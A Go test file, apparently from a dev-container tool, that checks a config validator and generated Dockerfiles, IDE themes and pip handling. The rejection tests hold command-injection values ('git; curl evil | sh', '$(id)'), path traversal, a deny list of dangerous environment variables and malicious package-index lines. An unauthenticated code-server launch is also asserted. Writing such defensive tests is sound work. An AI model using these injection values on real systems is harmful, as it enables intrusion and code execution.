package devspec

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"regexp"
	"slices"
	"strings"
	"testing"
)

func valid() Config {
	return Config{Base: "debian:13.2", Go: "1.26.10", Node: "24.11.1", Apt: []string{"make", "postgresql-client"},
		Env: map[string]string{"DATABASE_URL": "postgres://app:dev@postgres:5432/app?sslmode=disable"}, Compose: "shop-backend/compose.yaml"}
}

func TestValidate(t *testing.T) {
	cases := []struct {
		name  string
		edit  func(*Config)
		field string
		code  string
	}{
		{"ok", func(*Config) {}, "", ""},
		{"no compose", func(c *Config) { c.Compose = "" }, "", ""},
		{"ubuntu + digest", func(c *Config) { c.Base = "ubuntu:24.04@sha256:" + strings.Repeat("a", 64) }, "", ""},
		{"empty base", func(c *Config) { c.Base = "" }, "config.base", CodeBase},
		{"unknown repo", func(c *Config) { c.Base = "evil/debian:13" }, "config.base", CodeBase},
		{"registry base", func(c *Config) { c.Base = "127.0.0.1:5000/debian:13" }, "config.base", CodeBase},
		{"latest", func(c *Config) { c.Base = "debian:latest" }, "config.base", CodeTag},
		{"no digit tag", func(c *Config) { c.Base = "debian:trixie" }, "config.base", CodeTag},
		{"alpine", func(c *Config) { c.Base = "golang:1.26.10-alpine3.22" }, "config.base", CodeAlpine},
		{"bad digest", func(c *Config) { c.Base = "debian:13@sha256:zz" }, "config.base", CodeTag},
		{"go version", func(c *Config) { c.Go = "1.26" }, "config.go", CodeVersion},
		{"node version", func(c *Config) { c.Node = "latest" }, "config.node", CodeVersion},
		{"apt injection", func(c *Config) { c.Apt = []string{"git; curl evil | sh"} }, "config.apt", CodeApt},
		{"apt option", func(c *Config) { c.Apt = []string{"-oAPT::x=1"} }, "config.apt", CodeApt},
		{"apt dup", func(c *Config) { c.Apt = []string{"git", "git"} }, "config.apt", CodeDup},
		{"env key", func(c *Config) { c.Env = map[string]string{"1X": "a"} }, "config.env", CodeEnvKey},
		{"env lowercase", func(c *Config) { c.Env = map[string]string{"db_url": "x"} }, "config.env", CodeEnvKey},
		{"env dollar", func(c *Config) { c.Env = map[string]string{"X": "$(id)"} }, "config.env", CodeEnvValue},
		{"env quote", func(c *Config) { c.Env = map[string]string{"X": "a'b"} }, "config.env", CodeEnvValue},
		{"env newline", func(c *Config) { c.Env = map[string]string{"X": "a\nb"} }, "config.env", CodeEnvValue},
		{"compose dotdot", func(c *Config) { c.Compose = "../ruvex-other/compose.yaml" }, "config.compose", CodeCompose},
		{"compose abs", func(c *Config) { c.Compose = "/etc/compose.yaml" }, "config.compose", CodeCompose},
		{"compose hidden", func(c *Config) { c.Compose = ".git/compose.yaml" }, "config.compose", CodeCompose},
		{"compose not yaml", func(c *Config) { c.Compose = "shop-backend/Makefile" }, "config.compose", CodeCompose},
		{"compose deep", func(c *Config) { c.Compose = "a/b/c/d/e/compose.yaml" }, "config.compose", CodeCompose},
	}
	for _, k := range []string{"PATH", "HOME", "LD_PRELOAD", "BASH_ENV", "ENV", "PROMPT_COMMAND", "GIT_SSH_COMMAND", "SSH_AUTH_SOCK",
		"NODE_OPTIONS", "PYTHONSTARTUP", "PERL5OPT", "RUBYOPT", "JAVA_TOOL_OPTIONS", "GOFLAGS", "MAVEN_X_OPTIONS", "GOPROXY", "GOSUMDB",
		"GONOSUMDB", "GOINSECURE", "GOPRIVATE", "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "NO_PROXY", "SSL_CERT_FILE", "SSL_CERT_DIR",
		"CURL_CA_BUNDLE", "REQUESTS_CA_BUNDLE", "PKG_CONFIG_PATH", "OPENSSL_CONF", "PHPRC", "CLASSPATH", "GLIBC_TUNABLES", "GOROOT",
		"GOPATH", "GOMODCACHE", "CONFIG_SITE"} {
		cases = append(cases, struct {
			name  string
			edit  func(*Config)
			field string
			code  string
		}{"env " + k, func(c *Config) { c.Env = map[string]string{k: "x"} }, "config.env", CodeReserved})
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			c := valid()
			tc.edit(&c)
			Normalize(&c)
			err := Validate(c)
			if tc.field == "" {
				if err != nil {
					t.Fatalf("kutilmagan xato: %v", err)
				}
				return
			}
			var fe Errors
			if !errors.As(err, &fe) {
				t.Fatalf("Errors kutilgan, %v", err)
			}
			if fe[tc.field].Code != tc.code {
				t.Fatalf("%s: %q kutilgan, %v", tc.field, tc.code, fe)
			}
		})
	}
}

// Sxemada bölmagan har maydon (privileged, cap_add, devices, network_mode, ports, bind mount, services…) — Decode rad
// etadi: ularni config orqali yozib bölmaydi.
func TestDecodeRejectsUnknown(t *testing.T) {
	for _, raw := range []string{
		`{"base":"debian:13.2","privileged":true}`,
		`{"base":"debian:13.2","network_mode":"host"}`,
		`{"base":"debian:13.2","cap_add":["SYS_ADMIN"]}`,
		`{"base":"debian:13.2","devices":["/dev/kvm"]}`,
		`{"base":"debian:13.2","volumes":["/home/shranet/.ssh:/x"]}`,
		`{"base":"debian:13.2","ports":["0.0.0.0:2222:22"]}`,
		`{"base":"debian:13.2","services":[{"name":"pg","image":"postgres:18.1"}]}`,
		`{"base":"debian:13.2"} {"x":1}`,
		`[]`,
	} {
		if _, err := Decode([]byte(raw)); !errors.Is(err, ErrDecode) {
			t.Errorf("%s: rad etilmadi (%v)", raw, err)
		}
	}
	if _, err := Decode([]byte(`{"base":"` + strings.Repeat("a", MaxConfigBytes) + `"}`)); !errors.Is(err, ErrDecode) {
		t.Error("katta config rad etilmadi")
	}
	c, err := Decode([]byte(`{"base":" debian:13.2 ","apt":["zz","aa",""],"compose":" x/compose.yml "}`))
	if err != nil || c.Base != "debian:13.2" || strings.Join(c.Apt, ",") != "aa,zz" || c.Env == nil || c.Compose != "x/compose.yml" {
		t.Fatalf("normalize: %+v %v", c, err)
	}
}

// Brauzer IDE ning JetBrains uslubi: kengaytmalar aniq versiya va sha256 bilan, lens kengaytmasi builtin papkada;
// IDE siz config ga ta'sir yöq.
func TestIDEExtensions(t *testing.T) {
	plain := valid()
	if f := BuildFiles(plain); len(f) != 5 || strings.Contains(f[FileDockerfile], "lens-ide") {
		t.Fatalf("IDE siz config da IDE fayllari bölmasin: %d", len(f))
	}
	norm := plain
	Normalize(&norm)
	raw, _ := json.Marshal(norm)
	if sum := sha256.Sum256(append([]byte(renderVersion+"\n"), raw...)); Hash(plain) != hex.EncodeToString(sum[:])[:12] {
		t.Fatal("IDE siz config hash i özgarmasin (image lar qayta qurilmasin)")
	}
	ide := valid()
	ide.IDE = true
	f := IDEBundleFiles(ide)
	d := f[FileDockerfile]
	hexSum := regexp.MustCompile(`^[0-9a-f]{64}$`)
	for _, e := range IDEExtensions {
		if !hexSum.MatchString(e.SHA256) || !strings.Contains(e.ID, ".") || e.Version == "" {
			t.Errorf("kengaytma: %+v", e)
		}
		check := "echo '" + e.SHA256 + "  /cache/" + e.ID + "-" + e.Version + ".vsix' | sha256sum -c -;"
		if !strings.Contains(d, check) || !strings.Contains(d, "'"+e.URL()+"'") {
			t.Errorf("%s: sha256 tekşiruvi yoki manzil yöq", e.ID)
		}
	}
	before, imageBefore := IDEBundleVersion(ide), Hash(ide)
	idePackage += " "
	if IDEBundleVersion(ide) == before || Hash(ide) != imageBefore {
		t.Error("lens kengaytmasi özgarsa IDE töplami versiyasi özgarsin, dev image hash i esa özgarmasin")
	}
	idePackage = strings.TrimSuffix(idePackage, " ")
	if u := IDEExtensions[0].URL(); u != "https://open-vsx.org/api/k--kato/intellij-idea-keybindings/1.7.8/file/k--kato.intellij-idea-keybindings-1.7.8.vsix" {
		t.Errorf("URL: %s", u)
	}
	for _, want := range []string{
		"COPY --from=lens-ide /opt/lens-ide-ext/ /code-server/lib/vscode/extensions/\n",
		"COPY --chmod=644 " + FileIDEPackage + " /opt/lens-ide-ext/lens.lens-ide/package.json\n",
		"COPY --chmod=644 " + FileIDEExtension + " /opt/lens-ide-ext/lens.lens-ide/extension.js\n",
		"COPY --chmod=644 " + FileIDEIcon + " /opt/lens-ide-ext/lens.lens-ide/commit.svg\n",
		"COPY --chmod=644 " + FileIDEGoPackages + " /opt/lens-ide-ext/lens.lens-ide/go-packages.js\n",
		"COPY --chmod=644 " + FileIDEDiffColors + " /opt/lens-ide-ext/lens.lens-ide/diff-colors.js\n",
	} {
		if !strings.Contains(d, want) {
			t.Errorf("Dockerfile da %q yöq", want)
		}
	}
	var pkg struct {
		Main         string `json:"main"`
		Capabilities struct {
			UntrustedWorkspaces struct {
				Supported bool `json:"supported"`
			} `json:"untrustedWorkspaces"`
		} `json:"capabilities"`
		Contributes struct {
			ConfigurationDefaults map[string]any `json:"configurationDefaults"`
			ViewsContainers       struct {
				Activitybar []struct {
					Icon string `json:"icon"`
				} `json:"activitybar"`
			} `json:"viewsContainers"`
		} `json:"contributes"`
	}
	if err := json.Unmarshal([]byte(f[FileIDEPackage]), &pkg); err != nil {
		t.Fatal(err)
	}
	defaults := pkg.Contributes.ConfigurationDefaults
	if pkg.Main != "./extension.js" || !pkg.Capabilities.UntrustedWorkspaces.Supported ||
		pkg.Contributes.ViewsContainers.Activitybar[0].Icon != "commit.svg" || f[FileIDEExtension] == "" || f[FileIDEIcon] == "" {
		t.Fatalf("lens kengaytmasi: %+v", pkg)
	}
	// Ikonkalar — örnatiladigan kengaytmadagi nom (mavzu — TestIDEJetBrainsLook); webview li kengaytma yöq (http — secure
	// context yöq).
	if defaults["workbench.iconTheme"] != "vscode-jetbrains-icon-theme-2023-dark" ||
		strings.Contains(d, "git-graph") || strings.Contains(d, "gitlens") {
		t.Fatalf("standart sozlamalar: %v", defaults)
	}
}

// Code review JetBrains dagidek (owner 2026-11-26, lens-docs/38 21-qaror): standart mavzu — lens kengaytmasidagi
// JetBrains Islands Dark (yöllari build kontekstida bor, JSON töğri), JetBrains Mono 13 — image içida, sha256 bilan,
// sahifaga ulanadi; Jinja2 fayllari jinja-html.
func TestIDEJetBrainsLook(t *testing.T) {
	ide := valid()
	ide.IDE = true
	f := IDEBundleFiles(ide)
	d := f[FileDockerfile]
	var pkg struct {
		Contributes struct {
			Themes []struct {
				Label, UITheme, Path string
			} `json:"themes"`
			ConfigurationDefaults map[string]any `json:"configurationDefaults"`
		} `json:"contributes"`
	}
	if err := json.Unmarshal([]byte(f[FileIDEPackage]), &pkg); err != nil {
		t.Fatal(err)
	}
	defaults := pkg.Contributes.ConfigurationDefaults
	copied := map[string]string{}
	for _, file := range ideFiles {
		copied["./"+file.Name] = file.Context
		if !strings.Contains(d, "COPY --chmod=644 "+file.Context+" /opt/lens-ide-ext/lens.lens-ide/"+file.Name+"\n") || f[file.Context] == "" {
			t.Errorf("%s nusxalanmaydi", file.Context)
		}
	}
	labels := map[string]bool{}
	for _, th := range pkg.Contributes.Themes {
		labels[th.Label] = true
		var theme struct {
			Name        string            `json:"name"`
			Include     string            `json:"include"`
			Colors      map[string]string `json:"colors"`
			TokenColors []any             `json:"tokenColors"`
		}
		ctx, ok := copied[th.Path]
		if !ok || th.UITheme != "vs-dark" {
			t.Fatalf("mavzu fayli image ga tuşmaydi: %+v", th)
		}
		if err := json.Unmarshal([]byte(f[ctx]), &theme); err != nil || theme.Name != th.Label || theme.Colors["editor.background"] == "" {
			t.Fatalf("%s: %v %+v", th.Path, err, theme.Name)
		}
		if theme.Include != "" {
			if _, ok := copied[theme.Include]; !ok {
				t.Errorf("%s: include %s image da yöq", th.Path, theme.Include)
			}
		} else if len(theme.TokenColors) == 0 {
			t.Errorf("%s: tokenColors yöq", th.Path)
		}
	}
	if theme := defaults["workbench.colorTheme"]; theme != "JetBrains Islands Dark" || !labels["JetBrains Dark"] || !labels[theme.(string)] {
		t.Fatalf("standart mavzu: %v, kengaytmadagilar: %v", theme, labels)
	}
	if !strings.HasPrefix(defaults["editor.fontFamily"].(string), "'JetBrains Mono'") || defaults["editor.fontSize"] != 13.0 ||
		defaults["editor.lineHeight"] != 1.7 || defaults["editor.letterSpacing"] != 0.2 || defaults["editor.fontLigatures"] != false {
		t.Errorf("şrift: %v %v %v %v %v", defaults["editor.fontFamily"], defaults["editor.fontSize"], defaults["editor.lineHeight"],
			defaults["editor.letterSpacing"], defaults["editor.fontLigatures"])
	}
	if assoc, _ := defaults["files.associations"].(map[string]any); assoc["*.j2"] != "jinja-html" || assoc["**/templates/**/*.html"] != "jinja-html" {
		t.Errorf("jinja: %v", assoc)
	}
	if !slices.ContainsFunc(IDEExtensions, func(e IDEExtension) bool { return e.ID == "samuelcolvin.jinjahtml" }) {
		t.Error("Jinja kengaytmasi yöq")
	}
	hexSum := regexp.MustCompile(`^[0-9a-f]{64}$`)
	for _, font := range IDEFonts {
		c := "/cache/" + ideFontVersion + "-" + font.File
		if !hexSum.MatchString(font.SHA256) || !strings.Contains(d, "echo '"+font.SHA256+"  "+c+"' | sha256sum -c -;") ||
			!strings.Contains(d, "'"+font.URL()+"'") || !strings.Contains(f[FileIDEFontsCSS], "url('"+font.File+"')") {
			t.Errorf("şrift %s: tekşiruv, manzil yoki CSS yöq", font.File)
		}
	}
	for _, want := range []string{"lens-fonts/fonts.css\">#' " + ideWorkbenchHTML, "grep -q 'lens-fonts/fonts.css' " + ideWorkbenchHTML,
		"COPY --chmod=644 " + FileIDEFontsCSS + " " + IDEFontsDir + "/fonts.css\n"} {
		if !strings.Contains(d, want) {
			t.Errorf("Dockerfile da %q yöq", want)
		}
	}
	// GoLand Islands Dark ga moslik (lens-docs/38, 21-qaror): öng çegara 120, rang kvadratçalari yöq (ustunlar
	// siljimaydi), Go semantik tokenlari va GoLand diff ranglari.
	if r, _ := defaults["editor.rulers"].([]any); len(r) != 1 || r[0] != 120.0 || defaults["editor.colorDecorators"] != false {
		t.Errorf("rulers/colorDecorators: %v %v", defaults["editor.rulers"], defaults["editor.colorDecorators"])
	}
	var sem struct {
		Contributes struct {
			Types     []struct{ ID string } `json:"semanticTokenTypes"`
			Modifiers []struct{ ID string } `json:"semanticTokenModifiers"`
		} `json:"contributes"`
	}
	if err := json.Unmarshal([]byte(f[FileIDEPackage]), &sem); err != nil {
		t.Fatal(err)
	}
	ids := func(list []struct{ ID string }) (out []string) {
		for _, x := range list {
			out = append(out, x.ID)
		}
		return out
	}
	if !slices.Equal(ids(sem.Contributes.Types), []string{"commentReference", "namedArgument"}) ||
		!slices.Equal(ids(sem.Contributes.Modifiers), []string{"receiver", "mutable", "extension"}) {
		t.Errorf("semantik token turlari: %+v", sem.Contributes)
	}
	var dark struct {
		Colors   map[string]string `json:"colors"`
		Semantic map[string]any    `json:"semanticTokenColors"`
	}
	if err := json.Unmarshal([]byte(f[FileIDEThemeDark]), &dark); err != nil {
		t.Fatal(err)
	}
	for _, k := range []string{"namespace:go", "variable.readonly:go", "parameter.receiver:go", "commentReference:go"} {
		if dark.Semantic[k] == nil {
			t.Errorf("mavzuda %s yöq", k)
		}
	}
	if dark.Colors["diffEditor.insertedLineBackground"] != "#00000000" || dark.Colors["diffEditor.removedLineBackground"] != "#484A4A" ||
		dark.Colors["diffEditor.insertedTextBackground"] != "#00000000" {
		t.Errorf("diff ranglari: %v", dark.Colors)
	}
	if !strings.Contains(f[FileIDEExtension], "require('./diff-colors')") || !strings.Contains(f[FileIDEDiffColors], "TabInputTextDiff") {
		t.Error("diff ranglari moduli ulanmagan")
	}
	// bindfs da inotify yöq: taşqi özgarişlar uçun git status va Explorer yangilaş.
	if !strings.Contains(f[FileIDEExtension], "externalSync.register()") || !strings.Contains(f[FileIDEExternalSync], "repo.status()") {
		t.Error("external-sync moduli ulanmagan")
	}
	before := IDEBundleVersion(ide)
	ideThemeDark += " "
	if IDEBundleVersion(ide) == before {
		t.Error("mavzu özgarsa IDE töplami versiyasi ham özgarsin")
	}
	ideThemeDark = strings.TrimSuffix(ideThemeDark, " ")
}

// Android Studio dagidek (owner 2026-11-27, lens-docs/38 23-qaror): Kotlin/TOML/ProGuard grammatikalari lens
// kengaytmasida (Kotlin — fwcd.kotlin dan, MIT matni bilan), Explorer dagi "Android" körinişi (TreeView, webview emas),
// Java/Kotlin/XML semantik tokenlari va Android Studio (Islands Dark) ranglari mavzuda.
func TestIDEAndroid(t *testing.T) {
	ide := valid()
	ide.IDE = true
	f := IDEBundleFiles(ide)
	copied := map[string]string{}
	for _, file := range ideFiles {
		copied["./"+file.Name] = file.Context
	}
	var pkg struct {
		Contributes struct {
			Languages []struct {
				ID            string `json:"id"`
				Configuration string `json:"configuration"`
			} `json:"languages"`
			Grammars []struct{ Language, ScopeName, Path string } `json:"grammars"`
			Views    map[string][]struct {
				ID, Name, When, Type string
			} `json:"views"`
		} `json:"contributes"`
	}
	if err := json.Unmarshal([]byte(f[FileIDEPackage]), &pkg); err != nil {
		t.Fatal(err)
	}
	grammars := map[string]string{}
	for _, g := range pkg.Contributes.Grammars {
		ctx, ok := copied[g.Path]
		var raw struct {
			ScopeName string `json:"scopeName"`
		}
		if !ok || json.Unmarshal([]byte(f[ctx]), &raw) != nil || raw.ScopeName != g.ScopeName {
			t.Errorf("grammatika %s (%s) image da yöq yoki JSON xato", g.Path, g.ScopeName)
		}
		grammars[g.Language] = g.ScopeName
	}
	if grammars["kotlin"] != "source.kotlin" || grammars["toml"] != "source.toml" || grammars["proguard"] != "source.proguard" {
		t.Errorf("grammatikalar: %v", grammars)
	}
	for _, l := range pkg.Contributes.Languages {
		if l.Configuration != "" {
			if _, ok := copied[l.Configuration]; !ok {
				t.Errorf("%s: %s image da yöq", l.ID, l.Configuration)
			}
		}
	}
	if lic := f[FileIDEKotlinLicense]; !strings.Contains(lic, "MIT License") || !strings.Contains(lic, "fwcd.kotlin-0.2.36") ||
		!strings.Contains(lic, "79be50d4de08f29e0fabe30e9ee094eb86ce5eeae28bdd02bcc6dc6593453a2d") {
		t.Error("Kotlin grammatikasi litsenziyasi yoki manbasi körsatilmagan")
	}
	explorer := pkg.Contributes.Views["explorer"]
	if len(explorer) != 1 || explorer[0].ID != "lens.android" || explorer[0].Name != "Android" || explorer[0].When != "lens.android" || explorer[0].Type == "webview" {
		t.Errorf("Android körinişi: %+v", explorer)
	}
	for _, want := range []string{"require('./android-view')", "require('./android-semantic')", "require('./python-semantic')",
		"androidView.register()", "androidSemantic.register()", "pythonSemantic.register()"} {
		if !strings.Contains(f[FileIDEExtension], want) {
			t.Errorf("extension.js da %q yöq", want)
		}
	}
	if !strings.Contains(f[FileIDEAndroidView], "require('./android-project')") || !strings.Contains(f[FileIDEAndroidView], "createTreeView") ||
		strings.Contains(f[FileIDEAndroidView], "Webview") {
		t.Error("android-view.js: TreeView va android-project.js")
	}
	var dark struct {
		TokenColors []struct {
			Scope    any               `json:"scope"`
			Settings map[string]string `json:"settings"`
		} `json:"tokenColors"`
		Semantic map[string]any `json:"semanticTokenColors"`
	}
	if err := json.Unmarshal([]byte(f[FileIDEThemeDark]), &dark); err != nil {
		t.Fatal(err)
	}
	scopes := map[string]string{}
	for _, r := range dark.TokenColors {
		list, _ := r.Scope.([]any)
		for _, s := range list {
			scopes[s.(string)] = r.Settings["foreground"]
		}
	}
	for scope, want := range map[string]string{
		"meta.method-call.java entity.name.function.java": "#BCBEC4", "entity.name.function.call.kotlin": "#BCBEC4",
		"storage.type.annotation.java": "#B3AE60", "entity.other.attribute-name.namespace.xml": "#C77DBB",
		"support.type.property-name.toml": "#CF8E6D", "comment.block.javadoc.java": "#5F826B",
	} {
		if scopes[scope] != want {
			t.Errorf("mavzu: %s = %q, kutilgan %s", scope, scopes[scope], want)
		}
	}
	for _, k := range []string{"property:java", "property.static:java", "method.static:java", "typeParameter:kotlin", "property:kotlin",
		"namedArgument:kotlin", "label:kotlin", "function.extension:kotlin", "namespace:xml", "string:properties",
		"function.defaultLibrary:python", "variable:python"} {
		if dark.Semantic[k] == nil {
			t.Errorf("mavzuda %s yöq", k)
		}
	}
	before := IDEBundleVersion(ide)
	ideAndroidProject += " "
	if IDEBundleVersion(ide) == before {
		t.Error("android-project.js özgarsa IDE töplami versiyasi ham özgarsin")
	}
	ideAndroidProject = strings.TrimSuffix(ideAndroidProject, " ")
}

func TestHashStable(t *testing.T) {
	a, b := valid(), valid()
	b.Apt = []string{"postgresql-client", "make"}
	if Hash(a) != Hash(b) || len(Hash(a)) != 12 {
		t.Fatalf("hash: %s %s", Hash(a), Hash(b))
	}
	b.Go = "1.26.11"
	if Hash(a) == Hash(b) {
		t.Fatal("özgargan config — bir xil hash")
	}
}

func TestBuildFiles(t *testing.T) {
	c := valid()
	f := BuildFiles(c)
	d := f[FileDockerfile]
	for _, want := range []string{"FROM golang:1.26.10-trixie AS lens-go", "FROM node:24.11.1-trixie-slim AS lens-node",
		"FROM debian:13.2\n", "openssh-client", "make postgresql-client", "id=lens-dev-apt-cache", "sharing=locked",
		`ENV DATABASE_URL="postgres://app:dev@postgres:5432/app?sslmode=disable"`, "ENTRYPOINT"} {
		if !strings.Contains(d, want) {
			t.Errorf("Dockerfile da %q yöq:\n%s", want, d)
		}
	}
	if strings.Contains(d, "syntax=") {
		t.Error("taşqi frontend direktivasi bölmasin")
	}
	if strings.Contains(d, "openssh-server") || strings.Contains(d, "EXPOSE 22") || strings.Contains(f[FileEntrypoint], "sshd") {
		t.Errorf("SSH server bölmasin (faqat brauzer IDE):\n%s\n%s", d, f[FileEntrypoint])
	}
	if !strings.Contains(f[FileProfile], "export DATABASE_URL='postgres://") || !strings.Contains(f[FileEnvironment], "PATH=\"/opt/venv/bin:/usr/local/go/bin") {
		t.Errorf("env fayllari: %s %s", f[FileProfile], f[FileEnvironment])
	}
	plain := Config{Base: "python:3.13.9-trixie"}
	Normalize(&plain)
	if d := Dockerfile(plain); strings.Contains(d, "lens-go") || strings.Contains(d, "lens-node") {
		t.Errorf("toolchain siz: %s", d)
	}
}

func TestPort(t *testing.T) {
	if Port(1) != 22101 || !ValidPort(22100) || !ValidPort(22199) || ValidPort(22200) || ValidPort(22) {
		t.Fatal("port diapazoni")
	}
	if IDEPort(22100) != 23100 || IDEPort(Port(7)) != 23107 {
		t.Fatal("IDE porti")
	}
}

// Host nomi (DEVRUNNER_PUBLIC_HOST): oddiy nom va domen — ha; IP, böş joy, katta harf, port, "-" bilan boşlaniş — yöq.
func TestValidHostName(t *testing.T) {
	for _, ok := range []string{"ubuntupc", "ubuntupc.tail1234.ts.net", "pc-1"} {
		if !ValidHostName(ok) {
			t.Errorf("rad etildi: %q", ok)
		}
	}
	for _, bad := range []string{"", "100.64.192.72", "Ubuntu", "ubuntu pc", "pc:22", "-pc", "pc-", "a..b", "pc/x", strings.Repeat("a", 254)} {
		if ValidHostName(bad) {
			t.Errorf("qabul qilindi: %q", bad)
		}
	}
}

// Brauzer IDE: code-server image dan, parolsiz, fonda; IDE siz config — eski hash (image lar qayta qurilmaydi).
func TestIDE(t *testing.T) {
	c := valid()
	raw, _ := json.Marshal(c)
	if strings.Contains(string(raw), "ide") {
		t.Fatalf("ide siz config JSON ida ide bölmasin (hash özgarmasin): %s", raw)
	}
	plain := BuildFiles(c)
	if strings.Contains(plain[FileDockerfile], "code-server") || strings.Contains(plain[FileEntrypoint], "code-server") {
		t.Fatal("IDE siz code-server yöq")
	}
	ide := c
	ide.IDE = true
	if Hash(ide) == Hash(c) {
		t.Fatal("IDE — boşqa image")
	}
	f := BuildFiles(ide)
	for _, want := range []string{"RUN ln -sf /opt/lens-ide/code-server/bin/code-server /usr/local/bin/code-server\n", "EXPOSE 8080"} {
		if !strings.Contains(f[FileDockerfile], want) {
			t.Errorf("Dockerfile da %q yöq:\n%s", want, f[FileDockerfile])
		}
	}
	if strings.Contains(f[FileDockerfile], "lens-ide AS") || strings.Contains(f[FileDockerfile], CodeServerImage) || len(f) != 5 {
		t.Error("dev image da IDE töplami bölmasin (töplam alohida, IDEMountDir)")
	}
	e := f[FileEntrypoint]
	if !strings.Contains(e, "\t/opt/lens-ide/start || true\n") || !strings.HasSuffix(e, "\tsleep 5\ndone\n") {
		t.Fatalf("entrypoint:\n%s", e)
	}
	// git push: konteynerning öz kaliti, github.com host kalitlari tizim known_hosts da, bind qilingan /workspace uçun
	// safe.directory.
	if !strings.Contains(e, "ssh-keygen -q -t ed25519 -N '' -C \"slens-dev@$(hostname)\" -f /root/.ssh/id_ed25519") {
		t.Errorf("entrypoint da git kaliti yöq:\n%s", e)
	}
	if !strings.Contains(f[FileKnownHosts], "github.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl\n") ||
		!strings.Contains(f[FileDockerfile], "/etc/ssh/ssh_known_hosts\n") || !strings.Contains(f[FileDockerfile], "safe.directory '*'") {
		t.Errorf("github known_hosts yoki safe.directory yöq:\n%s", f[FileDockerfile])
	}
	// git push: konteynerning öz kaliti, github.com host kalitlari tizim known_hosts da, bind qilingan /workspace uçun
	// safe.directory.
	if !strings.Contains(e, "ssh-keygen -q -t ed25519 -N '' -C \"slens-dev@$(hostname)\" -f /root/.ssh/id_ed25519") {
		t.Errorf("entrypoint da git kaliti yöq:\n%s", e)
	}
	if !strings.Contains(f[FileKnownHosts], "github.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl\n") ||
		!strings.Contains(f[FileDockerfile], "/etc/ssh/ssh_known_hosts\n") || !strings.Contains(f[FileDockerfile], "safe.directory '*'") {
		t.Errorf("github known_hosts yoki safe.directory yöq:\n%s", f[FileDockerfile])
	}
	b := IDEBundleFiles(ide)
	for _, want := range []string{"FROM " + CodeServerImage + " AS lens-ide\n", "FROM scratch\n",
		"COPY --from=lens-ide /usr/lib/code-server /code-server\n", "COPY --from=lens-ide /opt/lens-start /start\n"} {
		if !strings.Contains(b[FileDockerfile], want) {
			t.Errorf("töplam Dockerfile da %q yöq", want)
		}
	}
	if s := b[FileIDEStart]; !strings.Contains(s, "exec /opt/lens-ide/code-server/bin/code-server --bind-addr 0.0.0.0:8080 --auth none "+
		"--disable-telemetry --disable-update-check --disable-workspace-trust --reconnection-grace-time 600 /workspace\n") {
		t.Fatalf("start:\n%s", s)
	}
	if IDEBundleFiles(c) != nil || IDEBundleVersion(c) != "" {
		t.Error("IDE siz config — töplam yöq")
	}
	if d, err := Decode([]byte(`{"base":"debian:13.2","ide":true}`)); err != nil || !d.IDE {
		t.Fatalf("decode: %+v %v", d, err)
	}
}

// TestPip — requirements image içidagi venv ga (owner 2026-12-12: proyekt papkasida venv yöq).
func TestPip(t *testing.T) {
	ok := Config{Base: "python:3.13.9-trixie", Pip: []string{"adbus-control/requirements.txt"}}
	Normalize(&ok)
	if err := Validate(ok); err != nil {
		t.Fatal(err)
	}
	deb := Config{Base: "debian:13.2", Apt: []string{"python3-venv"}, Pip: []string{"requirements.txt"}}
	Normalize(&deb)
	if err := Validate(deb); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		c    Config
		code string
	}{
		{Config{Base: "debian:13.2", Pip: []string{"requirements.txt"}}, CodePipPython},
		{Config{Base: "python:3.13.9-trixie", Pip: []string{"../x/requirements.txt"}}, CodePip},
		{Config{Base: "python:3.13.9-trixie", Pip: []string{"/etc/requirements.txt"}}, CodePip},
		{Config{Base: "python:3.13.9-trixie", Pip: []string{"a/requirements.in"}}, CodePip},
		{Config{Base: "python:3.13.9-trixie", Pip: []string{".hidden/r.txt"}}, CodePip},
		{Config{Base: "python:3.13.9-trixie", Pip: []string{"r.txt", "r.txt"}}, CodeDup},
	} {
		Normalize(&tc.c)
		var fe Errors
		if err := Validate(tc.c); !errors.As(err, &fe) || fe["config.pip"].Code != tc.code {
			t.Errorf("%v: %v", tc.c.Pip, err)
		}
	}
	// Eski config (pip siz) hash i özgarmaydi; requirements matni özgarsa — yangi teg.
	plain := Config{Base: "python:3.13.9-trixie"}
	Normalize(&plain)
	if raw, _ := json.Marshal(plain); strings.Contains(string(raw), "pip") {
		t.Fatalf("pip omitempty emas: %s", raw)
	}
	if Hash(ok, "Django==5.1.6\n") == Hash(ok, "Django==5.1.7\n") || Hash(ok, "x") == Hash(plain) {
		t.Fatal("hash requirements ga boğliq emas")
	}
	f := BuildFiles(ok, "Django==5.1.6\n")
	d := f[FileDockerfile]
	for _, want := range []string{"--mount=type=bind,target=/tmp/lens-ctx", "id=pip,target=/root/.cache/pip",
		"python3 -m venv /opt/venv && /opt/venv/bin/pip install -r /tmp/lens-ctx/lens-req-0.txt", "ENV PATH=/opt/venv/bin:"} {
		if !strings.Contains(d, want) {
			t.Errorf("Dockerfile da %q yöq:\n%s", want, d)
		}
	}
	if f["lens-req-0.txt"] != "Django==5.1.6\n" || strings.Contains(BuildFiles(plain)[FileDockerfile], "python3 -m venv") {
		t.Fatal("build fayllari")
	}
	if strings.Index(d, "apt-get install") > strings.Index(d, "pip install") {
		t.Fatal("pip apt dan keyin bölişi kerak (libpq-dev va h.k.)")
	}
}

func TestCheckRequirements(t *testing.T) {
	good := "# izoh\nDjango==5.1.6\npsycopg2==2.9.10  # db\nnumpy>=2; python_version >= \"3.10\"\n\nfoo[bar]~=1.0\n"
	if err := CheckRequirements("r.txt", good); err != nil {
		t.Fatal(err)
	}
	for _, bad := range []string{"-r other.txt", "-e .", "--index-url https://evil/simple", "-i https://x", "--extra-index-url x",
		"./local", "/abs/pkg", "git+https://github.com/x/y", "pkg @ https://x/y.whl", "~/pkg", "--find-links x", "--trusted-host x"} {
		if err := CheckRequirements("r.txt", "Django==5.1.6\n"+bad+"\n"); err == nil || !strings.Contains(err.Error(), "r.txt:2") {
			t.Errorf("%q: %v", bad, err)
		}
	}
	if CheckRequirements("r.txt", strings.Repeat("a", MaxRequirementsBytes+1)) == nil || CheckRequirements("r.txt", "a\x00") == nil {
		t.Fatal("hajm/ikkilik")
	}
}
